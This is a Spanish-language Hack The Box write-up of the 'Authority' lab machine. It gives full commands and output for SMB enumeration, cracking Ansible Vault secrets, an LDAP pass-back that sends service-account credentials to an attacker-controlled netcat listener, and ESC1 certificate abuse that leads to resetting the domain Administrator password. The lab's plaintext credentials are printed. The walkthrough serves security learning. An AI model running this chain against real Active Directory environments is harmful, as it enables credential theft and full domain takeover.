---
creator: nohh022
pubDatetime: 2026-12-19T01:00:00Z
title: Authority HTB
slug: authority-htb
platform: HTB
ogImage: ../../assets/images/htb/authority/authority.jpg
featured: true
tags:
  - windows server 
  - active directory
  - ldap pass-back
  - esc1
description:
  Write up de la máquina Authority de la plataforma Hack The Box (HTB)
---

## Información General

![logo](../../assets/images/htb/authority/authority.jpg)

## Table of contents

## Enumeración

La máquina Authority tiene la ip **10.129.229.56**  

### Descubrimiento de Puertos

Vamos a empezar enumerando todos los puertos abiertos de la máquina, así como los servicios y las versiones que se están ejecutando en ellos mediante la herramienta **nmap**.

```bash
nmap -sS -p- --open -sCV --min-rate 5000 -n -Pn 10.129.229.56

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods: 
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 20XX-XX-XX XX:XX:XX)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
|_ssl-date: 20XX-XX-XXTXX:XX:XX+00:00; +XXhXXmXXs from scanner time.
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 20XX-XX-XXTXX:XX:XX+00:00; +XXhXXmXXs from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
|_ssl-date: 20XX-XX-XXTXX:XX:XXX+00:00; +XXhXXmXXs from scanner time.
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 20XX-XX-XXTXX:XX:XX+00:00; +2h58m13s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8443/tcp  open  ssl/http      Apache Tomcat (language: en)
| ssl-cert: Subject: commonName=172.16.2.118
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
| tls-alpn: 
|_  h2
|_ssl-date: TLS randomness does not represent time
|_http-title: Site doesn't have a title (text/html;charset=ISO-8859-1).
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
56163/tcp open  msrpc         Microsoft Windows RPC

Host script results:
| smb2-time: 
|   date: 20XX-XX-XXTXX:XX:XX 
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: mean: XXhXXmXXs, deviation: 0s, median: XhXXmXXs
```

### Sincronización horario Windows Server

En el análisis de **nmap** observamos un **clock-skew**, es decir, hay un desfase entre la hora del Windows Server y la de nuestra máquina. Para solucionarlo, deshabilitamos la sincronización automática con **timedatectl** y sincronizamos la hora con el Windows Server mediante **rdate**.

```bash
sudo timedatectl set-ntp off
sudo rdate -n 10.129.229.56
```


### Samba

Comenzamos generando el archivo con los dominios que posee la máquina mediante **NetExec**.

```bash
nxc smb 10.129.229.56 --generate-hosts-file hosts.txt
```

Esto nos genera el archivo hosts.txt que contiene:

```
10.129.229.56     AUTHORITY.authority.htb authority.htb AUTHORITY
```

Agregamos ese contenido a nuestro **/etc/hosts**

```bash
cat hosts.txt | tee -a /etc/hosts
```


Vamos a tratar de conectarnos al servicio Samba mediante una **Null Session**.

```bash
nxc smb authority.htb -u '' -p ''
SMB         10.129.229.56   445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.229.56   445    AUTHORITY        [+] authority.htb\: 
``` 

La **Null Session** está permitida pero al tratar de enumerar los recursos compartidos nos arroja un mensaje de error.

```bash
nxc smb authority.htb -u '' -p '' --shares
SMB         10.129.229.56   445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.229.56   445    AUTHORITY        [+] authority.htb\: 
SMB         10.129.229.56   445    AUTHORITY        [-] Error enumerating shares: STATUS_ACCESS_DENIED
``` 

Para evirtalo, usamos al usuario **guest** y no proporcionamos contraseña.

```bash
nxc smb authority.htb -u 'guest' -p '' --shares
SMB         10.129.229.56   445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.229.56   445    AUTHORITY        [+] authority.htb\guest: 
SMB         10.129.229.56   445    AUTHORITY        [*] Enumerated shares
SMB         10.129.229.56   445    AUTHORITY        Share           Permissions     Remark
SMB         10.129.229.56   445    AUTHORITY        -----           -----------     ------
SMB         10.129.229.56   445    AUTHORITY        ADMIN$                          Remote Admin
SMB         10.129.229.56   445    AUTHORITY        C$                              Default share
SMB         10.129.229.56   445    AUTHORITY        Department Shares                 
SMB         10.129.229.56   445    AUTHORITY        Development     READ            
SMB         10.129.229.56   445    AUTHORITY        IPC$            READ            Remote IPC
SMB         10.129.229.56   445    AUTHORITY        NETLOGON                        Logon server share 
SMB         10.129.229.56   445    AUTHORITY        SYSVOL                          Logon server share 
```

Podemos leer un directorio **Development**, así que, nos conectamos a samba para revisar su contenido.

```bash
impacket-smbclient authority.htb/guest:@10.129.229.56 -no-pass

# use Development
# ls Automation/Ansible/
drw-rw-rw-          0  Fri Mar 17 09:37:52 2023 .
drw-rw-rw-          0  Fri Mar 17 09:37:52 2023 ..
drw-rw-rw-          0  Fri Mar 17 09:37:52 2023 ADCS
drw-rw-rw-          0  Fri Mar 17 09:37:52 2023 LDAP
drw-rw-rw-          0  Fri Mar 17 09:37:52 2023 PWM
drw-rw-rw-          0  Fri Mar 17 09:37:52 2023 SHARE
```

Observamos un directorio **PWM** (**Password Management**), en el contexto de **LDAP** hace referencia a una aplicación web de gestión de contraseñas para directorios **LDAP**.

Revisando su directorio de samba encontramos en `/Automation/Ansible/PWM/defaults` un archivo **main.yml** que nos descargamos.

```bash
# cd /Automation/Ansible/PWM/defaults
# ls
drw-rw-rw-          0  Fri Mar 17 09:37:52 2023 .
drw-rw-rw-          0  Fri Mar 17 09:37:52 2023 ..
-rw-rw-rw-       1591  Sun Apr 23 18:51:38 2023 main.yml
# get main.yml
```


El archivo **main.yml** contiene contenido cifrado por **ansible-vault**.

```yaml
pwm_run_dir: "{{ lookup('env', 'PWD') }}"

pwm_hostname: authority.htb.corp
pwm_http_port: "{{ http_port }}"
pwm_https_port: "{{ https_port }}"
pwm_https_enable: true

pwm_require_ssl: false

pwm_admin_login: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          32666534386435366537653136663731633138616264323230383566333966346662313161326239
          6134353663663462373265633832356663356239383039640a346431373431666433343434366139
          35653634376333666234613466396534343030656165396464323564373334616262613439343033
          6334326263326364380a653034313733326639323433626130343834663538326439636232306531
          3438

pwm_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          31356338343963323063373435363261323563393235633365356134616261666433393263373736
          3335616263326464633832376261306131303337653964350a363663623132353136346631396662
          38656432323830393339336231373637303535613636646561653637386634613862316638353530
          3930356637306461350a316466663037303037653761323565343338653934646533663365363035
          6531

ldap_uri: ldap://127.0.0.1/
ldap_base_dn: "DC=authority,DC=htb"
ldap_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          63303831303534303266356462373731393561313363313038376166336536666232626461653630
          3437333035366235613437373733316635313530326639330a643034623530623439616136363563
          34646237336164356438383034623462323531316333623135383134656263663266653938333334
          3238343230333633350a646664396565633037333431626163306531336336326665316430613566
          3764
```

Vamos a descifrar su contenido. Para ello, extraemos los tres hashes y los guardamos por separado en tres archivos llamados pw_admin_login.txt, pwm_admin_password.txt y ldap_admin_password.txt, respectivamente.

A continuación, convertimos los hashes a un formato compatible con **John The Ripper** empleando **ansible2john**. 

```bash
ansible2john pw_admin_login.txt pw_admin_password.txt ldap_admin_password.txt > hashes.txt
```

Por último, empleamos **John** junto al diccionario **rockyou.txt** para obtener las contraseñas de cifrado de los archivos.

```bash
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt

!@#$%^&*         (pw_admin_password.txt)     
!@#$%^&*         (pw_admin_login.txt)     
!@#$%^&*         (ldap_admin_password.txt) 
```

Como vemos, las tres contraseñas coinciden. Utilizamos esa contraseña para descifrar los archivos creados anteriormente mediante **ansible-vault**.

```bash
ansible-vault decrypt pw_admin_login.txt
Vault password: 
Decryption successful

ansible-vault decrypt pw_admin_password.txt
Vault password: 
Decryption successful

ansible-vault decrypt ldap_admin_password.txt
Vault password: 
Decryption successful
```

Ya podemos revisar el contenido de los archivos.

```bash
cat pw_admin_login.txt
svc_pwm

cat pw_admin_password.txt
pWm_@dm!N_!23

cat ldap_admin_password.txt
DevT3st@123 
```


### Web PWM

Accedemos con el navegador al puerto 8443 de la máquina que contiene el portal web de **PWM**. Para llegar a él, debemos acceder a través del protocolo **https**.

Una vez dentro, encontramos un panel de login pero las credenciales obtenidas anteriormente no funcionan. Así que, entramos a `Configuration Manager`.

![home-pwm-web](../../assets/images/htb/authority/home-pwm-web.jpg)

Dentro tenemos un campo de acceso mediante contraseña. Iniciamos sesión con la contraseña descubierta anteriormente, `pWm_@dm!N_!23`.

![configuration-manager-password](../../assets/images/htb/authority/configuration-manager-password.jpg)

Una vez logueados, hacemos click en el desplegable de la derecha para poder acceder a `Configuration Editor`.

![configuration-editor](../../assets/images/htb/authority/configuration-editor.jpg)

## Explotación
### LDAP Pass-Back

En este apartado, podemos agregar la dirección de un servidor **LDAP** externo y probar su funcionamiento.

Por lo tanto, podemos realizar un **LDAP Pass-Back**, que consiste en modificar la configuración de un servicio que usa **LDAP** para enviar sus solicitudes de autenticación hacia un servidor **LDAP** controlado por un atacante. De esta forma, es posible obtener credenciales de acceso al dominio.

Para ello, empleamos **Netcat** para crear el servidor que recibirá las credenciales.

```bash 
nc -nlvp 636
``` 

En la web, agregamos la dirección de nuestro servidor **ldap**, la guardamos y pulsamos sobre `Test LDAP Profile`.

```bash 
ldap://10.XX.XX.XX:636
``` 

![ldap-pass-back](../../assets/images/htb/authority/ldap-pass-back.jpg)

Nuestro servidor de **Netcat** recibe las credenciales del usuario **svc_ldap**.

```
0Y`T;CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb�lDaP_1n_th3_cle4r!
``` 

Comprobamos la validez de las credenciales obtenidas.

```bash
nxc smb authority.htb -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!'
SMB         10.129.229.56   445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.229.56   445    AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r! 

nxc winrm authority.htb -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!'
WINRM       10.129.229.56   5985   AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 (name:AUTHORITY) (domain:authority.htb) 
WINRM       10.129.229.56   5985   AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r! (Pwn3d!)
```


Son válidas, por lo que nos conectamos al servicio **Winrm** como el usuario **svc_ldap**.

```bash
evil-winrm -i authority.htb -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!'

PS C:\Users\svc_ldap\Documents> whoami
htb\svc_ldap
C:\Users\svc_ldap\Documents> dir ..\Desktop
    Directory: C:\Users\svc_ldap\Desktop
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/18/2026   1:39 PM             34 user.txt
```

## Escalada de Privilegios
### Administrator (ESC1)

Revisamos los grupos a los que pertenece el usuario **svc_ldap**.

```powershell
PS C:\Users\svc_ldap\Desktop> whoami /groups

GROUP INFORMATION
-----------------
Group Name                                  Type             SID          Attributes
=========================================== ================ ============ ==================================================
Everyone                                    Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users             Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554 Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access     Alias            S-1-5-32-574 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                        Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users            Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization              Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication            Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Plus Mandatory Level Label            S-1-16-8448
```

**Svc_ldap** pertenece al grupo **Certificate Service DCOM Access**, grupo de seguridad vinculado a **Active Directory Certificate Services** (**AD CS**).

Por lo tanto, utilizamos **certipy-ad** para enumerar vulnerabilidades en **AD CS**.

```bash 
certipy-ad find -dc-ip '10.129.229.56' -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' -vulnerable -stdout

ASNIP>
Certificate Templates
  0
    Template Name                       : CorpVPN
    Display Name                        : Corp VPN
    Certificate Authorities             : AUTHORITY-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    <SNIP>
    Permissions
      Enrollment Permissions
        Enrollment Rights               : AUTHORITY.HTB\Domain Computers
                                          AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : AUTHORITY.HTB\Administrator
        Full Control Principals         : AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
        Write Owner Principals          : AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
        Write Dacl Principals           : AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
        Write Property Enroll           : AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
    [+] User Enrollable Principals      : AUTHORITY.HTB\Domain Computers
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
``` 

Se detecta la vulnerabilidad **ESC1**.

**ESC1** es una configuración incorrecta de una plantilla de certificados de **AD CS** que permite a usuarios con bajos privilegios solicitar certificados con el **Subject Alternative Name** (**SAN**) que ellos quieran. De esta forma, se puede suplantar la identidad de otros usuarios del dominio, incluyendo administradores.

Certipy nos indica que los permisos de inscripción sobre esta plantilla de certificados vulnerable pertenecen a **Domain Computers**, **Domain Admins** y **Enterprise Admins**. Por lo tanto, vamos a añadir un nuevo equipo al dominio para emplear su cuenta y poder realizar la explotación. 

Primero, revisamos si es posible crear nuevas cuentas de equipos en el dominio.

```bash
nxc ldap authority.htb -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' -M maq
LDAP        10.129.229.56   389    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 (name:AUTHORITY) (domain:authority.htb) (signing:Enforced) (channel binding:Never) 
LDAP        10.129.229.56   389    AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r! 
MAQ         10.129.229.56   389    AUTHORITY        [*] Getting the MachineAccountQuota
MAQ         10.129.229.56   389    AUTHORITY        MachineAccountQuota: 10
```

El valor de **MachineAccountQuota** es mayor que 0, lo que indica que los usuarios del dominio pueden crear cuentas de equipo, siempre que no existan restricciones adicionales.

Añadimos una cuenta de equipo llamado **Test$**.

```bash
impacket-addcomputer -computer-name 'Test$' -computer-pass 'Test1234!' -dc-host authority.htb 'authority.htb/svc_ldap:lDaP_1n_th3_cle4r!'

[*] Successfully added machine account Test$ with password Test1234!.
```

Utilizamos esta cuenta de equipo para solicitar un certificado con la identidad del usuario Administrator.

```bash
certipy-ad req -dc-ip '10.129.229.56' -u 'Test$' -p 'Test1234!' -target authority.htb -ca 'AUTHORITY-CA' -template CorpVPN -upn Administrator

[*] Requesting certificate via RPC
[*] Request ID is 6
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```


A continuación, utilizamos **Schannel** (**LDAPS**) para autenticarnos mediante el certificado obtenido y, posteriormente, modificar la contraseña de Administrator.

```bash
certipy-ad auth -dc-ip '10.129.229.56' -pfx administrator.pfx -ldap-shell

[*] Certificate identities:
[*]     SAN UPN: 'Administrator'
[*] Connecting to 'ldaps://10.129.229.56:636'
[*] Authenticated to '10.129.229.56' as: 'u:HTB\\Administrator'
Type help for list of commands

# whoami
u:HTB\Administrator

# change_password Administrator Test1234!
Got User DN: CN=Administrator,CN=Users,DC=authority,DC=htb
Attempting to set new password of: Test1234!
Password changed successfully!
```

Comprobamos que la contraseña del usuario Administrator se ha cambiado correctamente.

```bash
nxc smb authority.htb -u 'Administrator' -p 'Test1234!'
SMB         10.129.229.56   445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.229.56   445    AUTHORITY        [+] authority.htb\Administrator:Test1234! (Pwn3d!)
```

Por último, empleamos **NetExec** para ejecutar comandos como el usuario **Administrator**.

```bash
nxc smb authority.htb -u 'Administrator' -p 'Test1234!' -x 'dir C:\Users\Administrator\Desktop'
SMB         10.129.229.56   445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.229.56   445    AUTHORITY        [+] authority.htb\Administrator:Test1234! (Pwn3d!)
SMB         10.129.229.56   445    AUTHORITY        [+] Executed command via wmiexec
SMB         10.129.229.56   445    AUTHORITY         Directory of C:\Users\Administrator\Desktop
SMB         10.129.229.56   445    AUTHORITY        07/12/2023  12:21 PM    <DIR>          .
SMB         10.129.229.56   445    AUTHORITY        07/12/2023  12:21 PM    <DIR>          ..
SMB         10.129.229.56   445    AUTHORITY        XX/XX/20XX  XX:XX PM                34 root.txt
```
